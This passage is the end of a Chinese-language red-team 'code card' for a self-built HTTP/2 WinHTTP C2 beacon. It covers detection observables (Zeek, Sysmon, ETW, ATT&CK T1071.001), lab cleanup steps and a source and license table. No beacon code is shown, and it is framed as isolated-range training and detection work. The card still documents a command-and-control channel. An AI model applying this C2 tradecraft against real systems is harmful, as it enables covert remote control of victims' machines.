- 代理与 Zeek `http.log`：HTTP/2 成功时，支持 HTTP/2 解析的代理或 Zeek 记录版本 `HTTP/2.0` 与伪头 `:method`（本卡固定 `POST`）、`:path`（`<URI_POLL>`/`<URI_RESULT>`）；降级时版本为 `HTTP/1.1`，只出现普通请求行与 `Host` 头，且本机 `stderr` 同步出现 `protocol.downgrade`。Zeek HTTP 基础字段见 [Zeek HTTP 请求响应字段](../../../Zeek日志/ZeekHTTP请求响应字段/说明.md)，HTTP/2 帧与 HPACK 语义见 [nghttp2 帧解析与 HPACK 边界](../../../../Web安全/HTTP协议/nghttp2帧解析与HPACK边界/README.md)；本卡未在真实 Zeek 实例验证 HTTP/2 伪头落字段名，**精确字段写卡时回填**。
- 主机网络事件：Sysmon 事件 ID 3（NetworkConnect，默认禁用，需按目标端口/映像选择性开启）记录 `Image`、`ProcessGuid`、`Protocol`、`SourceIp`、`DestinationIp`、`DestinationPort`，表现为同一进程按 `BEACON_INTERVAL ± 20%` 周期连接 `<C2_HOST>:<C2_PORT>`，且因会话级复用连接，连接数少于轮询次数；事件 ID 22（DnsQuery）在 `<C2_HOST>` 为域名、首次解析或缓存过期时记录 `QueryName`、`QueryResults`、`Image`、`ProcessId`。字段说明见 [Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md) 与 Microsoft Learn Sysmon Events。
- WinHTTP ETW：可用 `netsh trace start ... provider=Microsoft-Windows-WinHttp` 采集 WinHTTP 栈追踪，`Microsoft-Windows-WebIO` 可作明文侧提供程序；具体事件 ID 与字段随系统版本与 manifest 变化，本机未抓取，**精确事件号与字段写卡时回填**。
- 服务端与日志关联：按 D04 日志，`poll.empty`/`poll.task` 按间隔周期出现，`result.complete`/`result.frag` 仅在任务后出现；异常时集中出现 `401 E_AUTH`、`404 E_NOT_FOUND`、`429 E_RATE_LIMIT`。客户端 `stderr` 的 `event=protocol.downgrade`/`protocol.unsupported` 与版本字符串可与代理/Zeek 的版本字段互相印证。
- ATT&CK 对照：T1071.001（Application Layer Protocol: Web Protocols，命令与控制战术，`https://attack.mitre.org/techniques/T1071/001/`）；本库专门的 ATT&CK 技术映射条目与经实测的 HTTP/2 检测规则：写卡时回填。可衔接资料：[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[HTTP beacon 轮询（WinHTTP）](../beacon/HTTP轮询WinHTTP.md)。

## 清理与回滚

- 停止程序：前台按 Ctrl+C（≤200ms 内置标志置位，逆序关闭句柄后退出 0），或在隔离靶场用 `taskkill /IM HTTP2_WinHTTP.exe /F` 结束自建进程；用 `tasklist | findstr HTTP2_WinHTTP` 确认无残留。
- 删除编译产物与临时文件：`HTTP2_WinHTTP.exe`、`HTTP2_WinHTTP.obj`、用于联调的 `cskf.json` 与 `stderr` 重定向日志；确认仓库与工作目录只剩源码文件，不提交任何二进制。
- 清除令牌与证书：在靶场轮换或吊销 `<AUTH_TOKEN>`，删除当前 shell 会话中的 `CSKF_AUTH_TOKEN`（Bash `unset CSKF_AUTH_TOKEN`，PowerShell `Remove-Item Env:CSKF_AUTH_TOKEN`），确认日志只含 `auth_token=***`；如为 `h2` 模式导入过自签测试 CA，从测试机「受信任的根证书颁发机构」移除，并删除实验用 `<TLS_CA>`、`<TLS_CERT>`、`<TLS_KEY>` 文件。
- 清理靶场服务：停止自建 nginx 或 Go http2 监听（含 `h2c` 明文监听），确认 `<C2_PORT>` 不再监听、会话/任务/结果测试数据已清空；如临时调整过系统代理或防火墙规则，恢复原值。
- 复验：重新连接 `<C2_HOST>:<C2_PORT>` 应因监听关闭或证书移除而失败；检查工作目录无 `.obj`/`.exe`/日志/配置残留，且普通新会话中不存在 `CSKF_*` 环境变量。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节：卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、四层配置注入、JSON Lines 日志字段、退出码与 `E_*` 短码。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：`beacon`/`task`/`result`/`ack`/`error` 信封字段、封装 A 与分片边界。
- [自研 HTTP(S) C2 服务端 API 契约](../server/API契约.md)（R-C2X-D04）：`/poll`、`/result` 的请求响应与状态码；第 1.1 节说明同一 TLS 监听同时接受 HTTP/1.1 与 HTTP/2（ALPN `h2`、`http/1.1`）。
- [HTTP beacon 轮询（WinHTTP）](../beacon/HTTP轮询WinHTTP.md)（R-C2X-01）：WinHTTP 调用链与日志格式的对照骨架。
- [控制通道与远程任务代码卡 README](../README.md)：R-C2X-53 用途与依赖说明。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-53 清单行与完成标准。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[Zeek HTTP 请求响应字段](../../../Zeek日志/ZeekHTTP请求响应字段/说明.md)、[nghttp2 帧解析与 HPACK 边界](../../../../Web安全/HTTP协议/nghttp2帧解析与HPACK边界/README.md)：检测观测衔接资料，仅相对链接引用，未复制正文。

### 官方文档与资料（取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft Learn：Option flags (Winhttp.h) | <https://learn.microsoft.com/en-us/windows/win32/winhttp/option-flags> | `WINHTTP_OPTION_ENABLE_HTTP_PROTOCOL`（`DWORD`，会话/请求句柄可设，Windows 10 1607 起）、`WINHTTP_PROTOCOL_FLAG_HTTP2 (0x1)`、默认 `0x0` 且不可禁用 HTTP/1.1、`WINHTTP_OPTION_HTTP_PROTOCOL_USED`、`WINHTTP_OPTION_HTTP_PROTOCOL_REQUIRED`、`WINHTTP_OPTION_DISABLE_STREAM_QUEUE` |
| Microsoft Learn：Query Info Flags (Winhttp.h) | <https://learn.microsoft.com/en-us/windows/win32/winhttp/query-info-flags> | `WINHTTP_QUERY_VERSION`（检索状态行中的 HTTP 版本）、`WINHTTP_QUERY_STATUS_CODE`、`WINHTTP_QUERY_FLAG_NUMBER` |
| Microsoft Learn：WinHttpQueryHeaders | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpqueryheaders> | 两阶段缓冲查询、`ERROR_INSUFFICIENT_BUFFER`、`WINHTTP_NO_HEADER_INDEX`、`WINHTTP_QUERY_FLAG_NUMBER` 返回 DWORD |
| Microsoft Learn：WinHttpSetOption / WinHttpOpenRequest / WinHttpSendRequest / WinHttpReceiveResponse / WinHttpReadData / WinHttpSetTimeouts | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsetoption>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpopenrequest>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsendrequest>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpreceiveresponse>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpreaddata>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsettimeouts> | `WINHTTP_FLAG_SECURE`、请求缓冲生命周期、同步读体以 0 字节结束、超时默认值 |
| Microsoft Learn：WinHTTP Error Messages / About WinHTTP | <https://learn.microsoft.com/en-us/windows/win32/winhttp/error-messages>、<https://learn.microsoft.com/en-us/windows/win32/winhttp/about-winhttp> | `ERROR_WINHTTP_INVALID_OPTION`、`ERROR_WINHTTP_TIMEOUT`、`ERROR_WINHTTP_SECURE_FAILURE`；TLS 由系统 Schannel 协商，HTTP/2 受系统版本与策略影响 |
| Microsoft Learn：Sysmon Events / Sysmon 下载页 | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events>、<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 事件 ID 3（NetworkConnect，默认禁用）、事件 ID 22（DnsQuery）字段与筛选 |
| RFC Editor：RFC 9110 / RFC 8259 | <https://www.rfc-editor.org/rfc/rfc9110.html>、<https://www.rfc-editor.org/rfc/rfc8259.html> | 200/204/400/401/404/413/429/503 语义；UTF-8 JSON、无 BOM、对象键唯一 |
| RFC Editor：RFC 7540（HTTP/2） | <https://www.rfc-editor.org/rfc/rfc7540.html> | TLS ALPN `h2` 与明文 prior-knowledge `h2c` 的协商差别、伪头 `:method`/`:path`；本卡仅作机制引用，未逐段核对原文 |
| MITRE ATT&CK：T1071.001 | <https://attack.mitre.org/techniques/T1071/001/> | Application Layer Protocol: Web Protocols（命令与控制战术） |
| Broadcom 知识库 / Wireshark Wiki（第三方） | <https://knowledge.broadcom.com/external/article/408073/how-to-generate-a-winhttp-event-log-for.html>、<https://wiki.wireshark.org/CaptureSetup/ETW/HTTPS> | `netsh trace ... provider=Microsoft-Windows-WinHttp` 与 `Microsoft-Windows-WebIO` 明文侧采集用法 |

### 许可

本卡源码与文字为项目原创内容，采用 MIT 许可（项目补写），编写日期 2026-12-22。Windows SDK、WinHTTP、Sysmon 文档归 Microsoft 所有，ATT&CK 归 The MITRE Corporation 所有，RFC 归 IETF 及各自作者所有，第三方知识库与 Wiki 归各自发布方所有；仅作出处标注，未复制其代码或正文。文中 `sid`、`tid`、令牌、时间戳、主机名与地址均为虚构靶场示例，不含真实 C2 地址、凭据与密钥。

取得日期：2026-12-22。
